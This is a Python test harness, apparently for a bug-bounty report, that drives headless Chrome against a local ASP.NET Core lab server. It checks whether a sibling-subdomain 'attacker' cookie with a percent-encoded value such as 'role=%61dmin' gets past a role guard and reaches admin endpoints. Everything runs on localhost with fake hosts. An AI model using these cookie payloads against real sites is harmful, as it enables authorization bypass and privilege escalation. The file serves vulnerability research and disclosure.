#!/usr/bin/env python3
"""Real Chrome arm for EOP-487 R1: host-only app cookie + sibling-subdomain Domain cookie."""
import json
import os
import shutil
import subprocess
import time
import uuid

LAB = os.path.dirname(os.path.abspath(__file__))
STATE = os.path.join(LAB, "state-browser")
PORT = 5977
CHROME = (os.environ.get("EOP487_CHROME")
          or shutil.which("google-chrome")
          or shutil.which("chromium")
          or shutil.which("chromium-browser")
          or "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome")
IFACE = "/Users/intelligence/dotnet-bounty/PACK-2026-12-16/src/aspnetcore/src/Http/Http/src/Internal/RequestCookieCollection.cs"


def browser_arms():
    return [
        {"name": "chrome_typed_pct61", "mode": "pct61", "target": "/admin-typed", "expect": 200,
         "expectHeader": "role=guest; role=%61dmin", "expectRole": "admin", "expectTyped": ["role=guest", "role=%61dmin"]},
        {"name": "chrome_typed_pct6d", "mode": "pct6d", "target": "/admin-typed", "expect": 200,
         "expectHeader": "role=guest; role=ad%6din", "expectRole": "admin", "expectTyped": ["role=guest", "role=ad%6din"]},
        {"name": "chrome_typed_admin_control", "mode": "admin", "target": "/admin-typed", "expect": 403,
         "expectHeader": "role=guest; role=admin", "expectRole": "admin", "expectTyped": ["role=guest", "role=admin"]},
        {"name": "chrome_parsed_pct61_control", "mode": "pct61", "target": "/admin-parsed", "expect": 403,
         "expectHeader": "role=guest; role=%61dmin", "expectRole": "admin", "expectTyped": ["role=guest", "role=%61dmin"]},
        {"name": "chrome_authz_pct61", "mode": "pct61", "target": "/authz-admin", "expect": 200,
         "expectHeader": "role=guest; role=%61dmin", "expectRole": "admin", "expectTyped": ["role=guest", "role=%61dmin"]},
        {"name": "chrome_authz_admin_control", "mode": "admin", "target": "/authz-admin", "expect": 403,
         "expectHeader": "role=guest; role=admin", "expectRole": "admin", "expectTyped": ["role=guest", "role=admin"]},
    ]


def http_json(method, path):
    import http.client
    c = http.client.HTTPConnection("127.0.0.1", PORT, timeout=10)
    c.request(method, path)
    r = c.getresponse()
    text = r.read().decode()
    c.close()
    return r.status, text


def start_server(rt):
    env = os.environ.copy()
    env["EOP487_PORT"] = str(PORT)
    env["EOP487_STATE"] = STATE
    env["EOP487_APP_HOST"] = "app.lab.test"
    env["EOP487_ATTACKER_HOST"] = "attacker.lab.test"
    env["DOTNET_CLI_TELEMETRY_OPTOUT"] = "1"
    log = open(os.path.join(LAB, "browser-server-" + rt + ".log"), "ab")
    proc = subprocess.Popen(["dotnet", os.path.join(LAB, "bin", "Release", rt, "eop487-r1-lab.dll")],
                            cwd=LAB, env=env, stdout=log, stderr=subprocess.STDOUT)
    for _ in range(150):
        try:
            st, _ = http_json("GET", "/info")
            if st == 200:
                return proc
        except Exception:
            time.sleep(0.2)
    proc.terminate()
    raise RuntimeError("server not ready")


def stop_server(proc):
    proc.terminate()
    try:
        proc.wait(timeout=10)
    except subprocess.TimeoutExpired:
        proc.kill()


def run_chrome(mode, target, profile):
    url = f"http://app.lab.test:{PORT}/issue-guest?mode={mode}&target={target}"
    cmd = [CHROME, "--headless=new", "--no-sandbox", "--disable-gpu", "--no-first-run", "--no-default-browser-check",
           "--disable-background-networking", "--disable-component-update", "--disable-sync",
           "--metrics-recording-only", "--disable-features=Translate,MediaRouter",
           "--user-data-dir=" + profile, "--no-proxy-server",
           "--host-resolver-rules=MAP app.lab.test 127.0.0.1, MAP attacker.lab.test 127.0.0.1",
           "--virtual-time-budget=15000", "--dump-dom", url]
    try:
        cp = subprocess.run(cmd, capture_output=True, timeout=90)
        return cp.returncode, cp.stdout.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return 124, ""


def main():
    os.makedirs(STATE, exist_ok=True)
    iters = 5
    report = {"iterations": iters, "runtimes": {}}
    for rt in ("net11.0", "net10.0"):
        proc = start_server(rt)
        rt_results = {}
        try:
            for arm in browser_arms():
                outs = {}
                for i in range(iters):
                    http_json("POST", "/browser-record/clear")
                    prof = os.path.join(LAB, "chrome-profiles", uuid.uuid4().hex)
                    os.makedirs(prof, exist_ok=True)
                    rc, dom = run_chrome(arm["mode"], arm["target"], prof)
                    # poll for the recorder to contain the target
                    rec = None
                    for _ in range(50):
                        st, text = http_json("GET", "/browser-record")
                        data = json.loads(text)
                        if arm["target"] in data:
                            rec = data[arm["target"]]
                            break
                        time.sleep(0.1)
                    ok = (rc == 0 and rec is not None and rec["status"] == arm["expect"]
                          and rec["cookieHeader"] == arm["expectHeader"]
                          and rec["parsedRole"] == arm["expectRole"]
                          and rec["typed"] == arm["expectTyped"]
                          and ((arm["target"] == "/authz-admin" and "STOCK_AUTHZ_ADMIN_SECRET" in dom if arm["expect"] == 200 else True)))
                    key = json.dumps({
                        "chrome_rc": rc, "record": rec,
                        "dom_has_win": "ADMIN_SECRET_COOKIE_PARSER_WIN" in dom,
                        "dom_has_stock": "STOCK_AUTHZ_ADMIN_SECRET" in dom,
                        "dom_has_guard": "GUARD_DENIED" in dom,
                    }, sort_keys=True)
                    outs[key] = outs.get(key, 0) + 1
                    shutil.rmtree(prof, ignore_errors=True)
                rt_results[arm["name"]] = {"expected_status": arm["expect"], "expected_header": arm["expectHeader"],
                                           "expected_parsed_role": arm["expectRole"], "observed": outs}
                print("==", rt, arm["name"], {k: v for k, v in outs.items()})
        finally:
            stop_server(proc)
        report["runtimes"][rt] = rt_results
    with open(os.path.join(LAB, "browser-results.json"), "w") as fh:
        json.dump(report, fh, indent=2)
    print("WROTE browser-results.json")


if __name__ == "__main__":
    main()
